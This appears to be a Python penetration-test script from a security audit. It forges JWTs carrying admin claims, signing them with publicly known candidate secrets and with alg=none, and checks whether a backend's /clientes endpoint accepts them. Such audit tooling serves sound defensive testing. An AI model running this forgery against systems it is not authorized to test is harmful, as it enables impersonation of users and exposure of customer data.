#!/usr/bin/env python3
"""Prueba de forja de JWT (OWASP A02/A07). Se ejecuta dentro de atlas-kali.
Lee secretos candidatos ("origen|valor", uno por linea) desde ~/.auditoria/secretos.txt
(directorio privado, permisos 700; ruta configurable con SECRETOS_FILE): valores publicos
(README, valor por defecto del codigo y del docker-compose). Nunca imprime el secreto,
solo su origen. Si el backend acepta un token firmado por el atacante con un secreto
publico, cualquiera puede suplantar a cualquier usuario de cualquier empresa."""
import json, os, time
import jwt, requests

API = os.environ.get("ATLAS_API") or os.environ.get("ATLAS_SCHEME", "http") + "://atlas-backend:4000"
SECRETOS = os.environ.get("SECRETOS_FILE", os.path.join(os.path.expanduser("~"), ".auditoria", "secretos.txt"))
claims = {"usuarioId": 1, "nombreUsuario": "admin", "empresaUsuarioId": 1, "empresaId": 1,
          "iat": int(time.time()), "exp": int(time.time()) + 600}
resultados = []

def probar(etiqueta, token):
    r = requests.get(f"{API}/clientes", headers={"Authorization": f"Bearer {token}"}, timeout=30)
    ok = r.status_code == 200
    n = len(r.json()) if ok and isinstance(r.json(), list) else 0
    resultados.append({"prueba": etiqueta, "status": r.status_code, "aceptado": ok, "clientes_expuestos": n})
    print(f"{etiqueta:55s} -> HTTP {r.status_code} {'ACEPTADO (token forjado valido)' if ok else 'rechazado'}")

with open(SECRETOS, encoding="utf-8") as fh:
    lineas = fh.read().splitlines()
for linea in lineas:
    if "|" not in linea:
        continue
    origen, secreto = linea.split("|", 1)
    probar(f"HS256 firmado con secreto de: {origen}", jwt.encode(claims, secreto, algorithm="HS256"))

# Algoritmo 'none' (token sin firma)
sin_firma = jwt.encode(claims, key=None, algorithm="none") if hasattr(jwt, "encode") else ""
probar("alg=none (token sin firma)", sin_firma)

with open("/auditoria/evidencias/03-explotacion/jwt-forja.json", "w", encoding="utf-8") as fh:
    json.dump(resultados, fh, indent=2, ensure_ascii=False)
